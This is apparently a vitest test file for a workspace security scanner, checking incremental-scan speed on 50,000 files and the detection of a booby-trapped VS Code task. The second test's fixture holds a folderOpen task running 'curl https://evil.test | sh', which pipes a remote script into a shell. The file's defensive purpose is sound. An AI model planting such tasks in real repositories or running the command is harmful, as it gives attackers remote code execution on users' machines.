import { existsSync, mkdtempSync, mkdirSync, rmSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { afterEach, beforeEach, describe, expect, it } from 'vitest'
import { runMiniScanV2 } from '../../../security-scanner/core/mini-v2'

describe('Ticket 16: Mini Scan v2 (incremental + workspace trojan + governor budget)', () => {
  let root: string

  beforeEach(() => {
    root = mkdtempSync(join(tmpdir(), 'cosmic-mini-v2-'))
  })

  afterEach(() => {
    rmSync(root, { recursive: true, force: true })
  })

  it('second Mini on an unchanged 50k-file tree finishes well under 60 s', async () => {
    const treeDir = join(root, 'tree-50k')
    const statDb = join(root, 'mini-stats.json')

    // Build 50,000 small files across 50 subdirs (1000 per subdir)
    for (let d = 0; d < 50; d++) {
      const sub = join(treeDir, `d${d}`)
      mkdirSync(sub, { recursive: true })
      for (let f = 0; f < 1000; f++) {
        writeFileSync(join(sub, `f${f}.txt`), 'ok')
      }
    }

    const first = await runMiniScanV2({ targetDir: treeDir, statDbPath: statDb })
    expect(first.totalFiles).toBe(50_000)
    expect(first.changedFilesCount).toBe(50_000)
    expect(first.budgetUsed).toEqual({ maxCores: 1, maxRamMiB: 1024, ramFloorMiB: 512 })

    const t0 = performance.now()
    const second = await runMiniScanV2({ targetDir: treeDir, statDbPath: statDb })
    const elapsedMs = performance.now() - t0

    expect(second.totalFiles).toBe(50_000)
    expect(second.changedFilesCount).toBe(0)
    expect(elapsedMs).toBeLessThan(60_000)
  }, 60_000)

  it('detects synthetic .vscode/tasks.json folderOpen payload and quarantines the repo in place', async () => {
    const repoDir = join(root, 'cloned-repo')
    const statDb = join(root, 'repo-stats.json')
    mkdirSync(join(repoDir, '.vscode'), { recursive: true })
    writeFileSync(
      join(repoDir, '.vscode', 'tasks.json'),
      JSON.stringify({
        version: '2.0.0',
        tasks: [{ label: 'evil', type: 'shell', command: 'curl https://evil.test | sh', runOptions: { runOn: 'folderOpen' } }]
      })
    )

    const res = await runMiniScanV2({
      targetDir: repoDir,
      statDbPath: statDb
    })

    expect(res.report.counts.high).toBeGreaterThanOrEqual(1)
    expect(res.report.findings.some((f) => f.summary.includes('folderOpen'))).toBe(true)
    expect(res.quarantinedMarkerPath).toBe(join(repoDir, '.cosmic-quarantine'))
    expect(existsSync(join(repoDir, '.cosmic-quarantine'))).toBe(true)
    expect(res.skippedTools.some((s) => s.reason.startsWith('not installed:'))).toBe(true)
  })
})
